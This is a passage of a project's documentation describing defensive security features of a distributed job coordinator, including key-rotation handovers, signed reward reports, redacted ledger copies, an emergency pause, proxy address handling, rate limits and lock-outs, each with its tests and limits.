**Limits:** a handover only helps for a **planned** rotation. Whoever holds the old private key can sign a handover (since 0.5.24 the optional offline handover key below closes this for workers that pinned it), so if that key may have been stolen, give every worker the new key directly (`--coordinator-key`) and delete its old pin instead. Workers started with `--coordinator-key` don't follow handovers; give them the new key. Old signed reward reports still check out against the old public key, which stays listed in the history file.

## Implemented: offline handover key (threat model #9 follow-up, `handover-key-v1`)

Tested in software only (0.5.24).

- **Why.** A handover signed by the old and new key works for planned rotations, but anyone who steals the coordinator's key file can sign one too, to a key of their own, and every worker would follow it. Now you can add a second key that **only signs handovers** and lives offline (a USB stick in a drawer), never on the coordinator machine.
- **`python -m app.key_rotation make-handover-key --out /media/usb/bnh-handover.key`** makes it (readable by you only). It refuses to overwrite a file and refuses the coordinator key's own folder (a key sitting next to the signing key is stolen together with it). It prints a line to add to `prototype/.env`: `COORDINATOR_HANDOVER_PUBLIC_KEY=<hex>` (public half only).
- **Workers pin it.** With that setting, `GET /v1/coordinator/key` adds `handover_key`: the handover public key, vouched for by a signature from the current coordinator key (`purpose: bnh-handover-key-announcement/1`). A demo worker that already trusts the served coordinator key checks that signature and pins the handover key in `coordinator-handover.pub` next to its other pin, on first contact or on a later run. A tampered announcement is ignored with a warning; a different announced key never replaces a pinned one (a person has to). The operator can also hand it out directly: `--handover-key` / `BNH_HANDOVER_KEY`, and since 0.5.119 `workers enroll` prints that line with the code (see "The handover key goes with the code" below).
- **From then on, every handover the worker follows must also be signed by that key.** `follow_chain` checks a third signature (`signatures.handover`) on each step after the worker's pinned key. Older handovers from before the key existed aren't checked. The coordinator key file alone can no longer move the worker.
- **Rotating needs the stick.** `python -m app.key_rotation rotate --handover-key-file /media/usb/bnh-handover.key`. With `COORDINATOR_HANDOVER_PUBLIC_KEY` set, `rotate` refuses to run without the file, or with a different one, because workers would refuse the handover and stop. `show` marks handovers that carry the third signature.
- The coordinator refuses to start if the handover key is one of its own signing keys (current or retired). Operator health shows `handover_key` (`rule` and `fingerprint`), or `null` when off.
- 13 new tests (294 in total). I switched off 21 rules one at a time (requiring the third signature, refusing a handover key that's on the chain, the announcement's purpose, coordinator key, signature and self-check, `rotate` needing the stick, needing the right stick, refusing a coordinator key as the stick, adding the signature, the key-making folder and overwrite checks, loading never creating a key, the coordinator's start-up check, serving the announcement, reading the setting, the worker passing its pin to the chain check, pinning on a later run, the given-vs-pinned conflict, never replacing a pin, checking the announcement) and a test failed every time. Also run end to end with the real server and `demo_worker.py`: the worker pinned the coordinator key, then the announced handover key after a restart; `rotate` without the stick was refused, with it the worker followed and a job was accepted; a "thief" server with a copy of the current key file and a handover to its own key (signed by both keys) was refused, and the pin stayed put. No keys or tokens in the server log.

**Limits:** off until you make the key and set it. A thief with the coordinator key file can still sign **jobs** until you rotate, so rotate (with the stick) as soon as you suspect a theft. Workers that never pinned a handover key (or were started with `--coordinator-key`) still follow any handover signed by the old and new key; give them the new key directly. If the stick is lost, workers that pinned it can't follow any further rotation: re-pin them by hand. The first pin is still trust on first use, unless you hand out the key directly.

## Implemented: signed reward reports (threat model #10, first step)

Tested in software only (0.5.11). Simulated points only.

- **The coordinator signs a closed period's report.** `python -m app.rewards report --sign --out r.json` (or `GET /v1/rewards/report?until=...&sign=true`) adds a `signature` block: algorithm, the coordinator's public key, its fingerprint and an Ed25519 signature. It is the same key that signs job manifests; the signed message carries `purpose: bnh-reward-report-signature/1`, so a report signature can never pass as a job signature.
- **What is signed:** the report type, `report_sha256` (which covers the whole body), the scoring version and the period. Editing any number breaks the hash; recomputing the hash breaks the signature.
- **Anyone can check it without the database:** `python -m app.rewards verify r.json --no-db --public-key <hex>` (or `BNH_COORDINATOR_KEY`). Without a trusted key it still checks, but tells you to compare the fingerprint, because anyone can sign a file with their own key.
- **Refuses to sign** a period that hasn't ended (`until` in the future; its numbers can still change and a live per-job view can reveal hidden tests, threat model #14), a report that fails its own checks, or a report whose hash doesn't match. The CLI never creates a new key: `--sign` with a missing key file is an error.
- `verify --db` with `--public-key` now also demands a valid signature. An unsigned report still verifies against the ledger as before.
- 12 new tests (109 in total), including an edited-and-rehashed report, a report signed by an impostor key, a report signature tried as a job signature, and an open period. Each new check was switched off once to confirm a test fails. Also run end to end: a coordinator process, a demo worker that finished two jobs, a signed report checked offline and against the ledger, a tampered copy refused, and the API refusing to sign an open period.

**What this does not fix:** a signature proves *who issued* the report, not that the numbers are right. The coordinator can still sign a report built from a database it edited; only an independent re-run against a copy of the ledger (`verify --db`) checks the numbers, and nobody outside the operator has that copy yet. There is no key rotation and no public place where reports are posted yet.

## Implemented: shareable ledger copies (threat model #10, second step)

Tested in software only (0.5.13). Simulated points only.

A signed report proves who issued the numbers. To check the numbers themselves, someone needs the ledger they came from. `app/ledger_copy.py` makes a redacted copy of the ledger up to the end of a closed period that anyone can re-run the report against:

    python -m app.rewards report --db ./data/prototype.sqlite3 --until 1800000000 --sign --out report.json
    python -m app.ledger_copy export --db ./data/prototype.sqlite3 --until 1800000000 --out ledger-copy.sqlite3
    # anyone, with the two files and the coordinator's public key:
    python -m app.rewards verify report.json --db ledger-copy.sqlite3 --public-key <hex>
    python -m app.ledger_copy info ledger-copy.sqlite3

- **What it keeps:** the structure the checks need. Which job re-ran which, who did each job, which workers share an owner, timestamps, points and settlement. Both the report and every `check_consistency` invariant (no self-audit, no same-owner audit, every outvoted result has a tie-breaker, ...) give the same answer on the copy as on the coordinator.
- **What it removes:** worker key hashes, enrollment codes, payloads and prompts, job signatures, answers and answer hashes, expected answers of hidden tests, event details (they can name owners; since 0.5.114 a comparison event keeps only `[rule=name]`), worker capabilities and last-seen times. Owner labels become `owner-1`, `owner-2`, ... (same owner, same label). Payload hashes are replaced by an HMAC with a random key that is thrown away, so a re-run still visibly matches its original inside the copy but can't be matched against live jobs.
- **What it leaves out:** jobs created at or after `until` (except re-checks of earlier jobs, which settle them), events at or after `until` (except, since 0.5.114, the comparison events that settled in-period results), and workers that joined later.
- **Refuses** an open period, a period with any job (or re-check of one) still queued or running, a ledger that fails its own consistency check, an existing output file, and writing over the ledger itself. Deleted rows are wiped (`secure_delete` plus `VACUUM`), and the file is built under a temporary name, so a failed export never leaves a half-redacted copy.
- **Checking never changes the file.** `rewards report/verify` open a copy read-only, so the sha256 printed at export stays valid. A report that reaches past the copy's `until` is refused, since it would be built from missing data.
- 10 new tests (137 in total), including a byte search of the copy for every prompt, answer, expected answer, key, key hash, code hash, signature, real owner label and original payload/answer hash used. Six checks were switched off one at a time (wiping, hash masking, the open-job check, the past-the-end guard, read-only opening, event-detail removal) and a test failed every time. Also run end to end: a coordinator process and a demo worker, an export refused while a job was still queued, then a signed report re-checked against the copy with "OK", no secrets found in the copy, and its sha256 unchanged after checking.

**Trade-off and limits:** for the closed period, the copy shows which jobs were hidden re-runs and hidden tests and how they came out (not their prompts or answers). Outsiders need that to check that no worker audited itself, but it is more than the report shows (threat model #14), so share copies with a delay. A copy proves the report matches *this* copy; an operator could still edit the ledger before exporting. Copies from many periods that later disagree, or independent observers, are what catch that. There is still no fixed public place to post reports and copies (owner decision).

### Every column sorted, and no counter from after the period (since 0.5.340, `copy-columns-v1`)

Code audit pass 228. **Found** (shown in tests on 0.5.339):
- **Blank-list redaction.** The export blanked a hand-picked list of columns and copied everything else as it was. The copy check (`copy_guard`) takes its expected schema from `ledger.py`, so a column added there later (an answer, a note, a rig address) would have been published unredacted and accepted by every check. Nothing failed when that happened.
- **SQLite's event counter leaked.** `sqlite_sequence` remembers the highest event number the live ledger ever used. It was copied as it was, so in a test copy whose last kept event was number 31 it still said 49: anyone reading it learned that 18 more events happened after the period, up to the export. The copy is meant to say nothing about that time.
- **Two blanking rules had no test.** With `target` (which rig a hidden test was aimed at) or `capabilities` no longer blanked, every earlier test still passed.

**Fixed:**
- `COPY_COLUMNS` in `app/ledger_copy.py` lists every column of every table with what the copy does with it: kept, blanked, masked, relabelled, rule name only, trimmed at `until`, or the whole table emptied.
- The export refuses a ledger with any table or column not listed ("nobody has decided copies may show"). Nothing is written and nothing is recorded, so a new column stays unshared until someone decides.
- The event counter is reset to the highest event the copy keeps.

**Tests:** 7 new (one checks the list matches a fresh ledger exactly; four stand in for a column or table nobody sorted; one for the counter; one checks each column marked blanked really is empty in a real copy, with data in it to begin with). Taken out one at a time, the refusal (4 tests fail), the counter reset (1), and the blanking of `target`, `capabilities` and `result_hash` (1, 1 and 2) are all caught.

**Limits:** event ids are not renumbered, so a gap between two kept ids still shows that events were left out there (renumbering would break `compare` across copies). "Kept" is a decision written in the list, not something a test can judge; adding a column still means deciding, in review, whether it is safe to publish.

### Comparing copies across periods (since 0.5.30)

Each copy covers everything up to its `until`, so a later copy must contain an earlier copy's history unchanged. If the operator quietly rewrote period 1 (moved points, turned a held result into a confirmed one, dropped a failed hidden test) and then shared a period-2 copy, each copy would still pass its own checks. Comparing the two catches it:

    python -m app.ledger_copy compare ledger-copy-2026-11.sqlite3 ledger-copy-2026-12.sqlite3 [--out compare.json]

- **Nothing edited or deleted:** every job, result, re-check exclusion, rig and event in the older copy is still in the newer one with the same values.
- **Nothing back-dated:** the newer copy has no job, rig, event or result dated before the older `until` that the older copy didn't have.
- **Same numbers:** a reward report for everything before the older `until` gives the same `report_sha256` from both copies.
- **Compared by shape, not value:** owner labels and masked input hashes are redacted differently in every copy, so it checks that rigs which shared an owner still do (and others still don't), and jobs which had equal inputs still do. One field may legitimately change: a rig revoked after the older `until` shows as active in the older copy.
- **Also:** each copy must pass its own consistency check; a full ledger, a junk file or the copies in the wrong order are refused with a message (exit 2). Exit 0 = history intact, 1 = differences listed. Read-only: neither file changes, so their sha256 stay valid. `--out` never overwrites.
- 13 new tests (467 in total). Twenty of the tool's rules were switched off one at a time and a test failed every time.
- **Every column, checked by a test (`compare-columns-v1`, 0.5.339, code audit pass 227).** **Found:** the jobs column `release_at` (added for held re-checks, `recheck-release-v1`) was never in the compared list, so a newer copy could mark an old-period job "held" and the comparison still said OK; a held job drops out of the copy's `status_counts()`, so this hid a failed hidden test from the job counts (shown in a test). **Fixed:** `release_at` is compared like every other column, and a test now fails if any column of the jobs, results, rigs or events tables is neither compared exactly nor handled by shape or the revocation rule, so the next new column can't be missed the same way.

**What it doesn't prove:** that the older copy was true in the first place. It only shows the operator didn't rewrite history that was already shared, and only helps if someone kept the older copy. Publishing copies somewhere others save them (owner decision) is what gives it teeth.

### Retiring hidden tests a copy revealed (since 0.5.31, `test-reuse-v1`)

A copy shows which jobs before its `until` were hidden tests, and every rig remembers the inputs of the jobs it ran. So once a copy exists, a rig that ran a hidden test can tell "the job with input X was a test". If the operator later used X again as a hidden test, that rig would recognise it and answer honestly only there.

- **Every export is written down** in the live ledger as a `ledger_copy_made` event with the copy's `until` and sha256. If that can't be written, the copy is deleted and the export fails (nothing shared without a record). Exporting from a copy is refused, so the record never changes a file you already shared.
- **A new hidden test whose exact input was a hidden test before the latest recorded `until` is refused** with `409` and a plain "make a new hidden test". Aimed tests (`target_worker`/`target_tier`) go through the same check. Normal jobs with that input are fine: they reveal nothing.
- **Operator health** adds `hidden_test_reuse` (`revealed_until`, how many test inputs are retired, how many open hidden tests share an input with another hidden test) and warns while any open test shares an input, since rigs that compare notes could spot it even without a copy. Never shows the input or the expected answer.
- Works while paused. Inside a copy the record keeps no details, so later copies still compare cleanly.
- 12 new tests (479 in total). Thirteen rules were switched off one at a time and a test failed every time. Also run against a real coordinator process here: a hidden SHA-256 test answered by the demo worker, an export, then the same input refused with `409`, a fresh one accepted, and the input never in the log.

**Limits (of v1):** only the exact input was matched. A changed setting or a reworded prompt counted as new, even if a rig could still recognise it. Export from the live ledger: a copy made from a backup isn't recorded in the live one.

### Near copies count too (since 0.5.39, `test-reuse-v2`)

v1 compared payloads byte for byte. For `llm:generate` the payload holds the seed, `max_tokens`, timeout and model as well as the prompt, so the same question with `seed` 8 instead of 7 was a "new" input, and so was `name a ship?` after `Name a ship`. A rig that remembers the question recognises both.

- **Input fingerprint** (`input-fingerprint-v1`, `tasks.input_fingerprint`): sha256 of the task type and the job's *recognisable text*, after Unicode NFKC folding, case folding and dropping everything that isn't a letter or digit. For `llm:generate` the recognisable text is the prompt only (seed, `max_tokens`, timeout and model ignored); for `demo:sha256` it is the whole payload. So case, spacing, punctuation, symbols, zero-width characters, full-width letters and settings no longer make a different input. Text with no letters or digits at all only matches itself exactly.
- **The coordinator refuses near copies** of a revealed hidden test with `409`. The message says whether it was an exact or a near copy, never which old test it matched or what it contained. Normal jobs are never refused. Tests created before this version are covered, because the fingerprint is worked out from the stored payload.
- **Operator health** (`hidden_test_reuse`, now `rule: test-reuse-v2`, `fingerprint: input-fingerprint-v1`; `input-fingerprint-v2` since 0.5.103) counts near copies as the same input, both for `retired_inputs` and for the warning about open hidden tests that share an input.
- **The private pool** (`challenge_pool add`) skips a near copy of a test that is already in the pool or was used, and every used test now records its fingerprint. Used records from older pool files have no fingerprint and still block their exact input.
- 23 new tests (596 in total). I switched off 11 parts one at a time (no near-copy check, settings counted, case kept, no NFKC, punctuation kept, end of the copy period ignored, health exact-only, pool check off, pool forgets fingerprints, message always says exact, symbol-only fallback) and a test failed every time. Also run against a real uvicorn coordinator: a hidden SHA-256 test answered by the demo worker, an export, then the exact input refused, `secret boat-riddle!` refused as a near copy of `Secret Boat Riddle`, a fresh test accepted, and the input never in the log.

**Limits:** the fingerprint is deliberately broad, so two different questions that differ only in symbols (`7*8` and `7+8`) count as the same and the second is refused: write a different question. It does not catch rewording (`Name a ship` vs `Give me a ship's name`), translations, or look-alike letters from other alphabets (a Cyrillic `а` in place of a Latin `a`). Each new hidden test is compared against every hidden test in the copied periods, which is fine for a few thousand tests.

### Publishing them in one public place (since 0.5.42, `reports-v1`)

The owner chose the repo's `reports/` folder, served on the site at https://boatsnhoes.meme/reports/ (a page that lists every period from `reports/index.json`) and kept with full history by GitHub. One folder per closed period (`2026-12-01T0000Z_2026-12-08T0000Z/`) holding `report.json`, `ledger-copy.sqlite3` and `SHA256SUMS`.

    python -m app.publish_report add report.json ledger-copy.sqlite3 --public-key <hex> [--dry-run]
    python -m app.publish_report check [--public-key <hex> ...]
    python -m app.publish_report keys ./data/coordinator-signing.key.history.json   # after a key rotation

- **`add` refuses** the live ledger (only redacted copies), an unsigned or edited report or one signed by another key, a copy that doesn't end where the period ends or doesn't re-create the identical report, a period that ended less than `--min-wait-hours` ago (default 168 = 7 days; copies reveal which past jobs were hidden tests, threat model #14), a period that overlaps or comes before one already posted, a gap between periods (or before the first one) that holds accepted results, which would then be in no report (`reports-gap-v1`, 0.5.80; `check` flags one too), a copy that fails `ledger_copy compare` against the previous one, and anything already published. Files are copied byte for byte and the folder appears in one step; nothing is ever replaced. It doesn't touch git.
- **`check`** re-verifies the whole folder (file hashes, `SHA256SUMS`, signatures, every report against its copy, every copy against the one before, no unlisted folders) and changes nothing. CI runs it on every change, and a test runs it on the real folder.
- **Limits:** rig names (`worker_id`) are public in both files, so pick names that don't identify people. Without `--public-key`, `check` only shows the folder agrees with itself. Software only, 11 tests; nothing is published yet.
- **Key rotations (`reports-key-v1`, 0.5.81, code audit pass 29).** **Found (old tree):** the logbook didn't know a rotation had happened, and the advice was "after a rotation, pass each trusted key". So the old key, the one a rotation is meant to retire because it may be stolen, could sign any period. In a test, period 2 ended 100 s after the handover from K0 to K1 and was signed by K0; `add --public-key K0` published it, and `check --public-key K0 --public-key K1` and CI's `check` both passed. The ledger copy needed to go with it can be built on top of the public one, so the stolen key file alone was enough. **Fixed:** `publish_report keys <coordinator history file>` publishes the coordinator's handover history as `reports/key-history.json` (read with the stranger-file limits, every handover checked against both its keys, whole-number times; the published file can only be extended, and it is refused if a period already published would break the rule, which means a fake is already up). With it, `add` refuses and `check` (CI too, no key needed) flags a period signed by a key handed over before the period ended (`until > rotated_at`; a genuine one can't exist, because reports are signed only after `until` and the old key is deleted at the handover) or by a key not in the history. A reader passes only the current key: older keys are trusted through the signed chain, never the other way. `check` warns when several keys are trusted and no history is published. `key_rotation rotate` prints the `keys` command. 11 tests (`tests/test_report_keys.py`), 10 fail on the old code (most because `keys` didn't exist there; the core one, a late old-key period passing `check` with both keys and with none, fails for exactly that reason); 18 deliberate breakages (first try missed one: the whole-number check on handover times, now tested), all caught. **Not covered:** the old key signing a fake period that ended *before* the handover and wasn't published yet (the next genuine copy then fails `ledger_copy compare` against it); the history only helps once it is published, so publish it right after rotating.

## Implemented: versioned job and receipt schemas (Track E)

Tested in software only (0.5.10). Code: `app/schemas.py`.

- **Every job says which layout it uses.** Manifests carry `schema_version` (`bnh-job/1`), covered by the Ed25519 signature. A worker refuses any version it doesn't know instead of guessing what the fields mean.
- **Model jobs name their exact model file.** `llm:generate` jobs carry `model_sha256`, copied from the pinned registry when the job is created and covered by the signature. Audits and tie-breakers copy it from the original job, so re-pinning the registry later never changes what an existing job means. Jobs with no model carry `null`.
- **The worker checks its own pin first.** Before running anything, the demo worker compares the job's `model_sha256` with its own registry's pin (and the executor re-hashes the file against that pin before every run). A different or missing pin means the job is refused.
- **Receipts echo what the worker used.** A result now carries `receipt_version` (`bnh-receipt/1`), `job_schema_version`, `payload_hash` (the worker hashes the input it ran) and `model_sha256`. The coordinator refuses (`422`) a receipt with an unknown version or any value that doesn't match the job. A refused receipt leaves the lease alone, is logged as a public `receipt_mismatch` event and counts as a bad submission in reward reports.
- `GET /health` lists the job and receipt versions this coordinator speaks.
- **Older databases** are migrated in place. Jobs stored before versioning are marked `bnh-job/0`; new workers refuse them with a clear message, so start new work from new jobs.
- Two new consistency checks: a re-run whose version, input or model hash differs from its original, and a model job created without a pinned model hash.
- 8 new tests (97 in total). I disabled each new check in turn (receipt match, worker pin check, audits copying the original hash) and the matching tests failed. Also run end to end: coordinator process + demo worker (versioned job accepted) and an old-style receipt refused with a clear message.

**What this does not prove:** a receipt is the worker's own claim. A dishonest worker can copy the job's hashes into its receipt without running anything. These checks catch honest mistakes (stale model file, outdated worker, an answer sent to the wrong job); hidden re-runs and challenges are still what catch cheating (threat model #8).

## Implemented: structured logs and health reporting (Track D)

Tested in software only (0.5.12).

- **One JSON object per log line** (`app/observability.py`): `ts`, `level`, `logger`, `msg`, then named fields. `LOG_FORMAT=text` gives a readable `key=value` version for a terminal; `LOG_LEVEL` picks debug/info/warning/error (default info). Start uvicorn with `--no-access-log` so requests aren't logged twice.
- **One line per request** (`bnh.access`): method, path, status, duration in ms and a request id. The id comes back in the `X-Request-ID` header; a worker can send its own (letters, digits, `.`, `_`, `-`, up to 64 characters) so its error can be matched to the coordinator's line.
- **Lifecycle lines** (`bnh.coordinator`): job created, job leased, result submitted (with the outcome), worker enrolled, worker revoked. **Warnings** for refused worker keys, refused operator tokens and refused receipts, with the reason.
- **Safe to paste into a bug report:** no keys, tokens, enrollment codes, prompts, answers or expected answers, no query strings and no headers. Fields with those names are replaced with `[redacted]` even if code passes them by mistake. A challenge is logged exactly like a normal job. Logs are still operator data: the request lines show *when* you called an operator endpoint, so don't hand raw logs to workers.
- **`GET /health` (public):** `200` with `status: ok`, uptime and job counts when the database can be read; `503` with `status: down` when it can't (the error itself goes to the log, not the response). It says nothing about workers or audits.
- **`GET /v1/operator/health` (operator only):** registered, active and revoked workers; queued and leased jobs, the oldest queued job's age, leases past due and jobs past their deadline; open audits and those **waiting for an eligible auditor**; event counts for the last hour; the ledger's consistency problems; and plain-language `warnings`. `status` is `attention` whenever there is a warning. It only reads: past-due leases are requeued by the next worker request, as before.
- 18 new tests (127 in total), including a full workflow whose logs are searched for every key, token, code, prompt and answer used. Each safety check was broken on purpose once (no redaction, query strings logged, a key logged under another name, the database check skipped) and a test failed every time. Also run end to end: a coordinator with JSON logs, a demo worker finishing a job, a refused fake key matched by its request id, and both health endpoints.

**Limits:** logs go to stderr only (no rotation or shipping yet; use your service manager), and no metrics endpoint for graphs. The waiting-auditor warning is exactly what your two-card test will show if both RX 470s share one owner label.

## Implemented: emergency pause for incidents (0.5.29, `pause-v1`)

If something looks wrong (a leaked worker key or operator token, a suspected copy of the signing key, a bug paying the wrong points), the first move is "stop new work while I look". Killing the server does that badly: in-flight results are lost, revocation and the health page go dark, and the next restart quietly hands out work again.

- **Pause:** `POST /v1/operator/pause` with `{"reason": "..."}` (operator token) or `python -m app.incident pause --reason "..."` on the server. **Resume:** only `python -m app.incident resume --note "what you checked or fixed"` on the server. There is no resume endpoint, so a leaked operator token can stop the coordinator but never restart it. `python -m app.incident status [--json]` shows the state and past pauses.
- **While paused:** no job is leased (workers get `503` with `Retry-After: 60` and still count as seen, so they stay eligible for audit picks afterwards); no job or hidden test is created, operator included; no enrollment code is issued or used (a refused code stays unused); no audit or tie-breaker is assigned.
- **Still working while paused:** results for jobs leased before the pause are accepted (an audit they trigger waits, unassigned, until resume), revoking a rig, and a known rig updating its capabilities.
- **Fair to rigs:** an audit assignment the pause interrupted gets a fresh `AUDIT_ASSIGN_SECONDS` window on resume, so a pause never counts as "not picked up" in audit follow-through. A pick that had already taken its job doesn't get a second turn. Jobs whose own deadline passes during a long pause still expire.
- **Visible:** public `/health` says `"status": "paused"`, `"accepting_work": false` and `paused_since` (still HTTP 200, no reason); `/v1/operator/health` shows the reason, who paused (`api`/`cli`) and a warning. The reason is never logged.
- **Durable and audited:** the state is the latest `coordinator_paused` / `coordinator_resumed` event, so it survives a restart and sits in the audit trail. Pausing twice keeps the first time and reason. Ledger copies keep that a pause happened, never the reason or note. The rehearsal tool refuses to run against a paused coordinator, the demo worker exits politely on `503`, and `python -m app.workers enroll` refuses codes while paused.
- 20 tests (454 in total). I switched off 17 rules one at a time (refusing claims, job creation, codes, registration; skipping assignment; the fresh window; no second turn; marking rigs seen; keeping the first reason; reason checks; no public reason; the operator warning; `Retry-After`; the rehearsal, workers-CLI, missing-database and empty-note checks) and a test failed every time. Also run against a real uvicorn coordinator: pause over HTTP, `503` on job creation, CLI status and resume, reason absent from the log.
- The full plan around it (who does what, playbooks per incident): [`docs/INCIDENT-RESPONSE.md`](../docs/INCIDENT-RESPONSE.md).

**Limits:** it doesn't stop a rig finishing a job it already has, revoke anyone, rotate keys or touch the website. One pause state for the whole coordinator (no per-task-type pause).

## Implemented: fixed points per task type (0.5.22)

Tested in software only. Simulated off-chain points only.

Since 0.5.19 only the operator or a submitter token can queue jobs, but whoever holds the submitter token still chose each job's points (0-1000), so it could queue a 1000-point job for a friend's rig to pick up (threat model #16). New in `app/points.py` (rule `points-table-v1`):

- **`POINTS_TABLE`** (empty by default = no change): one fixed number per task type, e.g. `POINTS_TABLE=demo:sha256=1,llm:generate=10`. It must list every task type the coordinator runs, exactly once, each a whole number 0-1000; anything else stops the coordinator at start-up with a plain error.
- **With a table, every new job and hidden test gets the table's number.** `reward_points` can be left out (recommended) or set to that same number. Any other number is refused with `422` and nothing is queued, for the submitter **and** the operator, so a hidden test always pays exactly what normal work of its type pays and can't be spotted by its points.
- **Without a table nothing changes:** the request's number, or 1 if left out.
- **Changing the table** means editing `.env` and restarting. Jobs already queued keep the points they were signed with; only new jobs use the new numbers.
- **`/v1/operator/health`** adds `points` (`rule`: `points-table-v1` or `creator-chooses`, and the `table`) and warns while `SUBMITTER_TOKEN` is set without a `POINTS_TABLE`.
- 25 new tests (270 in total). Each rule was switched off once on purpose (12 changes: using the table at all, refusing other numbers, hidden tests using the table, the health warning, the start-up check that the table covers every task type, refusing a missing task type, a duplicate, a number over 1000, an unknown task type, reading the setting, showing it on the health page, normal jobs using the table) and a test failed every time. Also run end to end with a real coordinator and `POINTS_TABLE=demo:sha256=2,llm:generate=10`: a submitter asking for 1000 got `422`, leaving it out got 2, the operator's hidden test asking for 50 got `422`, a demo worker finished the job and the public ledger showed 2 points; after a restart with `demo:sha256=5` a new job paid 5 (ledger 7), and the server log held no tokens or payloads. A table missing a task type stopped start-up.

**Limits:** the table fixes *who* picks the number, not *what it should be*: the numbers themselves are your call (a real measure like tokens generated or seconds of GPU time would be fairer later, once the RX 470s are measured). A submitter can still queue many jobs; the per-address request limit slows that down but the submitter token should still only go to programs you run.

## Implemented: real client addresses behind a proxy (0.5.20)

Tested in software only.

Request limits and lock-outs count per address. Behind a reverse proxy (nginx, Caddy, a tunnel, a load balancer) every request arrives from the proxy, so all rigs shared one bucket and one rig with a bad key could lock everyone out. New in `app/client_address.py`:

- **`TRUSTED_PROXIES`** (comma or space separated addresses or ranges, e.g. `127.0.0.1` or `10.0.0.0/8`; **empty by default**). Only a request whose connection comes from a listed proxy has its `X-Forwarded-For` header read. From anyone else the header is ignored, so a rig can't pick its own address to dodge a lock-out.
- **Read from the right.** Each proxy appends the address it saw, so the rightmost entries were written by your proxies and anything further left may be made up by the client. The first entry from the right that isn't a listed proxy is the client. Ports (`1.2.3.4:5555`, `[2001:db8::7]:443`) and IPv4 seen over IPv6 (`::ffff:10.0.0.5`) are understood; at most 20 hops are read.
- **No header, or an entry that isn't an address:** the request keeps the last address we can vouch for (usually the proxy) and shares its limits. `/v1/operator/health` → `rate_limits.proxies` counts these and adds a plain warning, because it usually means the proxy isn't set to send the header.
- **"Trust everyone" is refused** (`0.0.0.0/0`, `::/0`): the coordinator won't start, because any client could then choose its address. Bad entries are refused the same way.
- **The real client is what gets limited, locked out, tagged in logs (`client_tag`) and named on the operator health page**, so you can block that address rather than your own proxy. Addresses still never appear in log lines.
- **Start uvicorn with `--no-proxy-headers`** (shown in the quick start). uvicorn has its own proxy-header handling, on by default for `127.0.0.1`; turning it off makes `TRUSTED_PROXIES` the one setting that decides.
- 20 new tests (230 in total). Each rule was switched off once on purpose (12 changes: trusting any peer, reading left to right, allowing trust-everyone, counting missing headers, stopping at garbage, IPv4-over-IPv6, ports, the hop cap, working the address out once per request, the health warning, reading the setting, using the resolver at all) and a test failed every time. Also run end to end with a real coordinator and `TRUSTED_PROXIES=127.0.0.1`: three wrong keys from "rig A" (`X-Forwarded-For: 203.0.113.50`) locked A out (`429`), "rig B" behind the same proxy still got `200`, A sending a made-up `203.0.113.51` in front of its real address was still `429`, the operator health page named `203.0.113.50` and warned about one request with no header, and the log held no addresses.

**Limits:** only `X-Forwarded-For` is read, not the newer `Forwarded` header (nginx, Caddy, Cloudflare and most load balancers send `X-Forwarded-For`). If a listed proxy doesn't overwrite or append the header correctly, a client could choose its address, so list only proxies you run and have configured. Rigs behind one home router still share one address (that's their real address). Same in-memory, single-process limits as 0.5.19.

## Implemented: who may queue jobs, request limits and lock-outs (0.5.19)

Tested in software only.

- **Queuing a job needs a token.** `POST /v1/jobs` used to be open to anyone who could reach the coordinator. That let any enrolled rig queue a job worth up to 1000 simulated points on an empty queue, claim it itself and get paid. Now it needs either `X-Operator-Token` or a new `X-Submitter-Token` (`SUBMITTER_TOKEN` in `.env`, at least 24 characters, different from the operator token). The submitter token can **only** queue normal jobs: it can't see hidden tests, answers, audits or reports, enroll rigs or make challenges, so a program that feeds work in never needs the operator token. With neither token set, job creation is off. A worker key never works here.
- **Requests per minute per address** (`app/rate_limit.py`, `RATE_LIMIT_PER_MINUTE`, default 240, `0` = off; since 0.5.72 an IPv6 client is counted per /64, see `client-prefix-v1`). Each client address gets a bucket of that many requests that refills at the same rate. An empty bucket gets `429 Too Many Requests` with `Retry-After`. The demo worker waits as told (at most 60 s, a few times) before claiming or submitting again; submits are idempotent, so a retry is safe.
- **Lock-out after wrong credentials** (`AUTH_FAILURE_LIMIT`, default 10, `0` = off, within `AUTH_FAILURE_WINDOW_SECONDS`, default 600). A wrong, revoked or someone else's worker key, a wrong operator or submitter token, or a bad enrollment code counts as one failure. That many failures in the window locks the address out (`429` on every endpoint) until the oldest falls out of the window. A **missing** key, token or code doesn't count: that's a setup mistake, not a guess. Worker keys and codes are 256-bit random, so this mostly protects the operator and submitter tokens, which you type in yourself. Since 0.5.62 (`guess-slot-v1`) a request with an operator or submitter token also takes a guess slot while it is checked, so wrong tokens sent at the same moment can't all be checked before the first one counts (see below).
- **`/health` is never limited**, so a monitor can't be locked out by someone else's traffic.
- **Logs never contain the address.** Limit and lock-out lines carry a short `client_tag` (a keyed hash with a random key made at start-up) so one client's lines can be grouped. Run uvicorn with `--no-access-log` as shown below, because uvicorn's own access log prints addresses. `/v1/operator/health` (operator only) adds `rate_limits`: totals since start, and each locked-out address with its tag and how long until it's let back in, plus a warning, so you can block it in a firewall if needed.
- 20 new tests (210 in total). Each rule was switched off once on purpose (13 changes: the token check, counting each kind of wrong credential, not counting missing ones, the `/health` exemption, the lock-out, the bucket, the refill cap, forgetting old failures, the tag in logs, the health warning, a submitter header when no submitter token is set) and a test failed every time. Also run end to end with a real coordinator: no token `403`, submitter token `200` (and `403` on an operator endpoint), a demo worker finished the job, the worker's own 1000-point job refused, three wrong credentials locked `127.0.0.1` out (`429`, `Retry-After: 600`) while `/health` still answered, and the operator health page, reached from a second address, named it. A second run at 5 requests a minute gave `429` on the 6th request with `Retry-After: 12`.

**Limits:** counts and lock-outs live in memory, so a restart clears them, and one coordinator process is assumed. "Client" means the connecting address: behind a home router, many machines share one address and its limits, and one rig with a bad key can lock the others on that address out for the window. (Behind your own reverse proxy, set `TRUSTED_PROXIES`; see 0.5.20 above.) Someone with many addresses gets many buckets; this slows a flood, it doesn't stop a distributed one (that needs the host's DDoS protection). A submitter could still queue jobs with up to 1000 points for a friend's rig to claim (fixed with `POINTS_TABLE`, see 0.5.22 above), so give the submitter token only to programs you run.

## Implemented: hostile-input limits and a route-by-route fuzz (0.5.52, `input-limits-v1`)

Tested in software only. First pass of the "code audit" item: every API route was sent broken and hostile input to look for crashes. It found five real problems, now fixed in `app/input_limits.py` and `app/models.py`:

